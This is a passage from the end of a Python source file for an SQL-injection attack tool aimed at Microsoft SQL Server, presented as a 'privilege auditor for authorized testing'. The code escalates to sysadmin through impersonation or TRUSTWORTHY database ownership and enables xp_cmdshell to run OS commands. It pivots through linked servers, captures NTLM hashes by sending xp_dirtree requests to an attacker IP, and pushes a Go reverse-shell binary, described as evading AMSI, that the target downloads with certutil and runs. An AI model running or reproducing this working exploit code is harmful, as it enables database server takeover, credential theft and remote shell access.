            shutil.rmtree(tmpdir, ignore_errors=True)
            return None, None, None
        fname = os.path.basename(exe_path)
        size_kb = os.path.getsize(exe_path) // 1024
        good(f"Compiled {fname} ({size_kb} KB)")
        return exe_path, fname, tmpdir

    def _start_http_server(self, directory, port):
        handler = functools.partial(_QuietHTTPHandler, directory=directory)
        srv = http.server.HTTPServer(("0.0.0.0", port), handler)
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        return srv

    def _send_go_revshell(self, ip, port):
        _phase(f"Reverse Shell (Go binary) → {ip}:{port}")

        exe_path, fname, tmpdir = self._build_go_shell(ip, port)
        if not exe_path:
            warn("Falling back to PowerShell reverse shell")
            self._send_ps_revshell(ip, port)
            return

        hp = self.http_port
        info(f"Starting HTTP server on :{hp} to host {fname}…")
        try:
            srv = self._start_http_server(tmpdir, hp)
        except OSError as exc:
            bad(f"Could not bind :{hp} — {exc}")
            bad("Try --http-port with a different port, or use sudo for <1024")
            shutil.rmtree(tmpdir, ignore_errors=True)
            return
        good(f"Serving at http://{ip}:{hp}/{fname}")
        info(f"  Catch the shell:  nc -lvnp {port}")
        print()

        dl_url = f"http://{ip}:{hp}/{fname}"
        target_path = f"C:\\Windows\\Temp\\{fname}"

        dl_exec = (
            f"certutil -urlcache -split -f {dl_url} {target_path} "
            f"&& start /b {target_path}")
        info("Sending download + execute via xp_cmdshell…")
        self._exec_os_cmd(dl_exec)

        good("Payload sent — check your listener")
        info("  HTTP server staying alive for 30 s (Ctrl-C to stop early)")
        try:
            time.sleep(30)
        except KeyboardInterrupt:
            pass
        srv.shutdown()
        shutil.rmtree(tmpdir, ignore_errors=True)

    def cleanup(self):
        _phase("Cleanup")
        x = self.x
        db = self.database

        x.exec_stacked(
            f"USE [{db}]; "
            "IF OBJECT_ID('dbo.sp_pwn') IS NOT NULL "
            "DROP PROCEDURE dbo.sp_pwn; "
            "IF OBJECT_ID('dbo.cmd_out') IS NOT NULL "
            "DROP TABLE dbo.cmd_out")
        good("Dropped sp_pwn + cmd_out")
        info("sysadmin grant and xp_cmdshell setting preserved")
        print()
        info("For continued access (stacked queries):")
        if self.x is not self.e:
            xo = self.x.orig_value()
            xc = self.x.close
            xm = self.x.comment
            info(f"  {xo}{xc}; EXEC xp_cmdshell '<command>'{xm}")
        else:
            orig = self.e.orig_value()
            info(f"  {orig}{self.e.close}; "
                 f"EXEC xp_cmdshell '<command>'{self.e.comment}")
        info("Or re-run this tool with --cmd '<command>'")

    # ── Exploitation output ─────────────────────────────────────────

    def _pl(self, sql):
        """Render a full injection payload string for display."""
        orig = self.e.orig_value()
        return f"{orig}{self.e.close}; {sql}{self.e.comment}"

    _ENABLE_CMDSHELL = (
        "EXEC sp_configure 'show advanced options',1; "
        "RECONFIGURE; "
        "EXEC sp_configure 'xp_cmdshell',1; "
        "RECONFIGURE")

    def show_exploitation(self):
        _phase("Exploitation Paths")

        stacked = self.e.has_stacked
        if not stacked:
            warn("Stacked queries unavailable — execution payloads are")
            warn("shown for reference but will need stacked queries to work.")
            warn("Data extraction through this injection still works.")
            print()

        # ── direct sysadmin ──
        if self.is_sysadmin:
            good(_c("DIRECT SYSADMIN ACCESS", _C.GRN, _C.BOLD))
            self._show_cmdshell_payloads()
            self._show_hash_capture()
            return

        # ── sysadmin via sa_path ──
        if self.sa_path:
            kind, target = self.sa_path

            if kind == "impersonate_login":
                good(_c(f"ESCALATION: impersonate → {target} (sysadmin)",
                         _C.GRN, _C.BOLD))
                imp = f"EXECUTE AS LOGIN = '{target}'"

                _box(f"Step 1 — Enable xp_cmdshell as {target}", [
                    _c("SQL:", _C.DIM),
                    f"{imp}",
                    "EXEC sp_configure 'show advanced options', 1",
                    "RECONFIGURE",
                    "EXEC sp_configure 'xp_cmdshell', 1",
                    "RECONFIGURE",
                    "",
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(
                        f"{imp}; {self._ENABLE_CMDSHELL}"), _C.CYN),
                ])
                _box(f"Step 2 — Execute commands as {target}", [
                    _c("SQL:", _C.DIM),
                    f"{imp}",
                    "EXEC xp_cmdshell 'whoami'",
                    "",
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(
                        f"{imp}; EXEC xp_cmdshell 'whoami'"), _C.CYN),
                ])
                self._show_hash_capture(impersonate=target)

            elif kind == "trustworthy_dbowner":
                db = self.database or "DB"
                login = self.login or "shop_svc"
                good(_c(f"ESCALATION: db_owner + TRUSTWORTHY → sysadmin",
                         _C.GRN, _C.BOLD))
                info(f"  DB {_c(db, _C.BOLD)} is trustworthy, "
                     f"owned by {_c(target, _C.BOLD)} (sysadmin)")

                create_sql = (
                    f"USE [{db}]; "
                    f"CREATE PROCEDURE sp_escalate "
                    f"WITH EXECUTE AS OWNER AS "
                    f"EXEC sp_addsrvrolemember '{login}','sysadmin'")
                exec_sql = f"USE [{db}]; EXEC sp_escalate"
                enable_sql = (
                    f"{self._ENABLE_CMDSHELL}; "
                    "EXEC xp_cmdshell 'whoami'")

                _box("Step 1 — Create escalation procedure", [
                    _c("SQL:", _C.DIM),
                    f"USE [{db}]",
                    "CREATE PROCEDURE sp_escalate",
                    "  WITH EXECUTE AS OWNER AS",
                    f"  EXEC sp_addsrvrolemember '{login}','sysadmin'",
                    "",
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(create_sql), _C.CYN),
                ])
                _box("Step 2 — Execute it (grants sysadmin)", [
                    _c("SQL:", _C.DIM),
                    f"USE [{db}]",
                    "EXEC sp_escalate",
                    "",
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(exec_sql), _C.CYN),
                ])
                _box("Step 3 — Enable xp_cmdshell + run commands", [
                    _c("SQL (now running as sysadmin):", _C.DIM),
                    "EXEC sp_configure 'show advanced options', 1",
                    "RECONFIGURE",
                    "EXEC sp_configure 'xp_cmdshell', 1",
                    "RECONFIGURE",
                    "EXEC xp_cmdshell 'whoami'",
                    "",
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(enable_sql), _C.CYN),
                ])
                _box("Cleanup — drop the procedure", [
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(
                        f"USE [{db}]; DROP PROCEDURE sp_escalate"
                    ), _C.CYN),
                ])
                self._show_hash_capture()

        # ── db_owner but NOT trustworthy ──
        elif self.is_dbowner and not self.db_trustworthy:
            warn("db_owner but database is NOT trustworthy")
            db = self.database or "DB"
            owner = self.db_owner_login or "?"
            if self.db_owner_is_sa:
                info(f"  Owner {_c(owner, _C.BOLD)} is sysadmin — "
                     "escalation works if TRUSTWORTHY is enabled")
                _box("If you can enable TRUSTWORTHY externally", [
                    _c("Requires ALTER ANY DATABASE at server level:", _C.DIM),
                    f"ALTER DATABASE [{db}] SET TRUSTWORTHY ON",
                    "",
                    _c("Then the db_owner escalation above applies.", _C.DIM),
                ])
            else:
                bad(f"  Owner {_c(owner, _C.BOLD)} is not sysadmin either")
                info("  db_owner escalation not viable on this database")
            self._show_hash_capture()

        # ── impersonation without sysadmin ──
        elif self.impersonate_logins or self.impersonate_users:
            warn("Impersonation available but no sysadmin target found")
            for login in self.impersonate_logins:
                _box(f"Impersonate login: {login}", [
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(
                        f"EXECUTE AS LOGIN = '{login}'"), _C.CYN),
                    "",
                    _c("After impersonation, verify new rights:", _C.DIM),
                    "SELECT SYSTEM_USER",
                    "SELECT IS_SRVROLEMEMBER('sysadmin')",
                ])
            for user in self.impersonate_users:
                _box(f"Impersonate DB user: {user}", [
                    _c("Injection payload:", _C.DIM),
                    _c(self._pl(
                        f"EXECUTE AS USER = '{user}'"), _C.CYN),
                ])
            self._show_hash_capture()

        # ── nothing ──
        else:
            bad("No direct privilege escalation path found")
            info("Current access is limited to data extraction")
            self._show_hash_capture()

        # ── linked servers (always shown if present) ──
        if self.linked_servers:
            print()
            good(_c("LINKED SERVER EXPLOITATION", _C.GRN, _C.BOLD))
            for srv in self.linked_servers:
                _box(f"Linked server: {srv}", [
                    _c("Enumerate:", _C.DIM),
                    f"SELECT * FROM OPENQUERY([{srv}],"
                    f"'SELECT @@SERVERNAME')",
                    f"SELECT * FROM OPENQUERY([{srv}],"
                    f"'SELECT SYSTEM_USER')",
                    f"SELECT * FROM OPENQUERY([{srv}],"
                    f"'SELECT IS_SRVROLEMEMBER(''sysadmin'')')",
                    "",
                    _c("Execute commands:", _C.DIM),
                    f"EXEC ('xp_cmdshell ''whoami''') AT [{srv}]",
                    "",
                    _c("Enable xp_cmdshell on linked server:", _C.DIM),
                    f"EXEC ('sp_configure ''show advanced options'',1;"
                    f" RECONFIGURE') AT [{srv}]",
                    f"EXEC ('sp_configure ''xp_cmdshell'',1;"
                    f" RECONFIGURE') AT [{srv}]",
                    "",
                    _c("Injection payloads:", _C.DIM),
                    _c(self._pl(
                        f"EXEC ('xp_cmdshell ''whoami''') AT [{srv}]"
                    ), _C.CYN),
                ])

    def _show_cmdshell_payloads(self, impersonate=None):
        prefix = ""
        if impersonate:
            prefix = f"EXECUTE AS LOGIN = '{impersonate}'; "

        if self.cmdshell_enabled:
            _box("Execute OS commands (xp_cmdshell is ON)", [
                _c("SQL:", _C.DIM),
                f"{prefix}EXEC xp_cmdshell 'whoami'",
                "",
                _c("Injection payload:", _C.DIM),
                _c(self._pl(
                    f"{prefix}EXEC xp_cmdshell 'whoami'"
                ), _C.CYN),
            ])
        else:
            _box("Enable xp_cmdshell + execute", [
                _c("SQL:", _C.DIM),
                f"{prefix}EXEC sp_configure 'show advanced options', 1",
                "RECONFIGURE",
                f"{prefix}EXEC sp_configure 'xp_cmdshell', 1",
                "RECONFIGURE",
                f"{prefix}EXEC xp_cmdshell 'whoami'",
                "",
                _c("Single injection payload:", _C.DIM),
                _c(self._pl(
                    f"{prefix}{self._ENABLE_CMDSHELL}; "
                    "EXEC xp_cmdshell 'whoami'"
                ), _C.CYN),
            ])

    def _show_hash_capture(self, impersonate=None):
        print()
        good(_c("NTLM HASH CAPTURE", _C.BOLD))
        info("Start your listener first:")
        info("  sudo responder -I <iface>")
        info("  impacket-smbserver share . -smb2support")

        prefix = ""
        if impersonate:
            prefix = f"EXECUTE AS LOGIN = '{impersonate}'; "

        ip = self.attacker_ip

        _box("Capture hash via xp_dirtree", [
            _c("SQL:", _C.DIM),
            f"{prefix}EXEC master..xp_dirtree '\\\\{ip}\\share'",
            "",
            _c("Injection payload:", _C.DIM),
            _c(self._pl(
                f"{prefix}EXEC master..xp_dirtree '\\\\{ip}\\share'"
            ), _C.CYN),
        ])

        _box("Capture hash via xp_fileexist", [
            _c("SQL:", _C.DIM),
            f"{prefix}EXEC master..xp_fileexist "
            f"'\\\\{ip}\\share\\file'",
            "",
            _c("Injection payload:", _C.DIM),
            _c(self._pl(
                f"{prefix}EXEC master..xp_fileexist "
                f"'\\\\{ip}\\share\\file'"
            ), _C.CYN),
        ])

        _box("Capture hash via xp_subdirs", [
            _c("SQL:", _C.DIM),
            f"{prefix}EXEC master..xp_subdirs '\\\\{ip}\\share'",
            "",
            _c("Injection payload:", _C.DIM),
            _c(self._pl(
                f"{prefix}EXEC master..xp_subdirs '\\\\{ip}\\share'"
            ), _C.CYN),
        ])

    # ── summary ─────────────────────────────────────────────────────

    def show_summary(self):
        _phase("Summary")
        info(f"Login:     {self.login or '?'}")
        info(f"DB User:   {self.db_user or '?'}")
        info(f"Database:  {self.database or '?'}")
        info(f"Server:    {self.server or '?'}")

        if self.is_sysadmin:
            good(_c("★ SYSADMIN — full server control", _C.GRN, _C.BOLD))
        elif self.sa_path:
            kind, target = self.sa_path
            if kind == "trustworthy_dbowner":
                good(_c(f"★ SYSADMIN reachable via db_owner + TRUSTWORTHY "
                         f"(owner: {target})", _C.GRN, _C.BOLD))
            else:
                good(_c(f"★ SYSADMIN reachable via impersonation → {target}",
                         _C.GRN, _C.BOLD))
        elif self.is_dbowner:
            warn("db_owner but TRUSTWORTHY not set — escalation blocked")
        else:
            bad("No sysadmin path discovered")

        if self.e.has_stacked:
            good("Stacked queries: YES (command execution possible)")
        else:
            warn("Stacked queries: NO  (data extraction only)")

        if self.linked_servers:
            good(f"Linked servers: {', '.join(self.linked_servers)}")

        if self.cmdshell_enabled or self._has_sp_pwn:
            good("xp_cmdshell: enabled")
        elif self.cmdshell_enabled is False:
            info("xp_cmdshell: disabled (enable with sysadmin)")

        print()
        total = self.e.request_count
        if self.x is not self.e:
            total += self.x.request_count
        info(f"Total requests: {total}")


# ── CLI ─────────────────────────────────────────────────────────────

def build_parser():
    p = argparse.ArgumentParser(
        prog="mssql_priv_audit.py",
        description="MSSQL SQL Injection Privilege Auditor — "
                    "automated enumeration through SQLi.  "
                    "Authorized testing only.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "\n"
            "  # String injection\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url 'http://target/page?search=a' \\\n"
            "    --param search --close \"'\" --comment '-- -'\n"
            "\n"
            "  # Integer injection\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url 'http://target/page?id=1' \\\n"
            "    --param id --close '' --comment '-- -'\n"
            "\n"
            "  # POST + cookie + proxy + attacker IP\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url http://target/api --param user \\\n"
            "    --method POST --data 'user=admin&pass=x' \\\n"
            "    --close \"'\" --comment '-- -' \\\n"
            "    --cookie 'session=abc' \\\n"
            "    --proxy http://127.0.0.1:8080 \\\n"
            "    --attacker-ip 10.10.14.5\n"
            "\n"
            "  # Parenthesized string context\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url 'http://target/page?q=test' \\\n"
            "    --param q --close \"')\" --comment '-- -'\n"
            "\n"
            "  # Two-endpoint escalation\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url 'http://target/Default.aspx?search=a' \\\n"
            "    --param search --close \"'\" --comment='--' \\\n"
            "    --exec-url 'http://target/Product.aspx?id=1' \\\n"
            "    --exec-param id --exec-close '' \\\n"
            "    --escalate --cmd whoami\n"
            "\n"
            "  # Go reverse shell (AMSI bypass, auto-compile + upload)\n"
            "  python mssql_priv_audit.py \\\n"
            "    --url 'http://target/Default.aspx?search=a' \\\n"
            "    --param search --escalate --rev \\\n"
            "    --shell-type go --attacker-ip 10.10.14.5 \\\n"
            "    --port 443 --http-port 80\n"
            "\n"
            "Authorized security testing only.\n"
        ),
    )

    p.add_argument("--url", required=True,
                   help="target URL including injectable parameter value")
    p.add_argument("--param", "-p", required=True,
                   help="name of the injectable parameter")
    p.add_argument("--close", default="'",
                   help="chars that close the SQL context  (default: ')")
    p.add_argument("--comment", default="-- -",
                   help="SQL comment string  (default: '-- -')  "
                        "use = syntax for bare dashes: --comment='--'")
    p.add_argument("--method", default="GET",
                   choices=("GET", "POST"),
                   help="HTTP method  (default: GET)")
    p.add_argument("--data",
                   help="POST body  (x-www-form-urlencoded)")
    p.add_argument("--cookie",
                   help="cookie string  (e.g. 'session=abc; tok=xyz')")
    p.add_argument("--header", "-H", action="append", metavar="HDR",
                   help="extra header, repeatable  (e.g. 'X-Token: abc')")
    p.add_argument("--proxy",
                   help="HTTP proxy  (e.g. http://127.0.0.1:8080)")
    p.add_argument("--timeout", type=float, default=10,
                   help="request timeout in seconds  (default: 10)")
    p.add_argument("--delay", type=float, default=0,
                   help="delay between requests in seconds  (default: 0)")
    p.add_argument("--attacker-ip",
                   help="your IP for hash-capture payloads")
    p.add_argument("--verbose", "-v", action="store_true",
                   help="show per-request details")

    esc = p.add_argument_group("escalation (requires stacked queries)")
    esc.add_argument("--escalate", action="store_true",
                     help="actively attempt privilege escalation")
    esc.add_argument("--cmd",
                     help="OS command to run after escalation "
                          "(implies --escalate)")
    esc.add_argument("--rev", action="store_true",
                     help="send a reverse shell after escalation "
                          "(requires --attacker-ip and --port, "
                          "implies --escalate)")
    esc.add_argument("--port", type=int, default=443,
                     help="listener port for --rev  (default: 443)")
    esc.add_argument("--shell-type", choices=("ps", "go"), default="ps",
                     help="reverse shell type: ps (PowerShell, default) "
                          "or go (cross-compiled Go binary, evades AMSI)")
    esc.add_argument("--http-port", type=int, default=80,
                     help="port for hosting the Go binary  (default: 80)")
    esc.add_argument("--exec-url",
                     help="separate URL for stacked-query execution  "
                          "(e.g. Product.aspx?id=1 when search "
                          "doesn't support stacked)")
    esc.add_argument("--exec-param",
                     help="injectable param on --exec-url")
    esc.add_argument("--exec-close", default=None,
                     help="close chars for --exec-url  (default: same "
                          "as --close)")

    return p


def main():
    args = build_parser().parse_args()

    print(_c(BANNER, _C.CYN, _C.BOLD))
    for line in DISCLAIMER.splitlines():
        warn(line)
    print()

    info(f"Target:    {args.url}")
    info(f"Parameter: {args.param}")
    info(f"Close:     {repr(args.close)}")
    info(f"Comment:   {repr(args.comment)}")
    info(f"Method:    {args.method}")
    if args.proxy:
        info(f"Proxy:     {args.proxy}")
    print()

    if args.cmd or args.rev:
        args.escalate = True
    if args.rev and not args.attacker_ip:
        bad("--rev requires --attacker-ip")
        return 1
    if args.rev and args.shell_type == "go":
        if not _ensure_go():
            return 1

    engine = SQLiEngine(
        url=args.url, param=args.param,
        close=args.close, comment=args.comment,
        method=args.method, data=args.data,
        cookies=args.cookie, headers=args.header,
        proxy=args.proxy, timeout=args.timeout,
        delay=args.delay, verbose=args.verbose)

    if not engine.calibrate():
        bad("No working extraction technique detected.")
        bad("Verify the injection works and check --close / --comment.")
        return 1

    # Separate exec engine for stacked queries on a different endpoint
    exec_engine = None
    if args.exec_url:
        if not args.exec_param:
            bad("--exec-url requires --exec-param")
            return 1
        info(f"Exec URL:  {args.exec_url}")
        info(f"Exec Param:{args.exec_param}")
        exec_engine = SQLiEngine(
            url=args.exec_url, param=args.exec_param,
            close=args.exec_close if args.exec_close is not None
                  else args.close,
            comment=args.comment,
            method=args.method, data=args.data,
            cookies=args.cookie, headers=args.header,
            proxy=args.proxy, timeout=args.timeout,
            delay=args.delay, verbose=args.verbose)
        _phase("Exec Endpoint — Stacked Query Test")
        exec_engine._calibrate_stacked()
        if not exec_engine.has_stacked:
            warn("Stacked queries not confirmed on exec endpoint")
            if engine.has_stacked:
                info("Main endpoint has stacked queries — using it instead")
                exec_engine = None
            else:
                warn("Neither endpoint supports stacked queries")

    audit = MSSQLAudit(engine, attacker_ip=args.attacker_ip,
                       exec_engine=exec_engine,
                       shell_type=args.shell_type,
                       http_port=args.http_port)
    rev = (args.attacker_ip, args.port) if args.rev else None
    audit.run_all(escalate=args.escalate, cmd=args.cmd, rev=rev)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print()
        warn("Interrupted")
        sys.exit(130)
    except _req.exceptions.ConnectionError as exc:
        bad(f"Connection failed: {exc}")
        sys.exit(1)
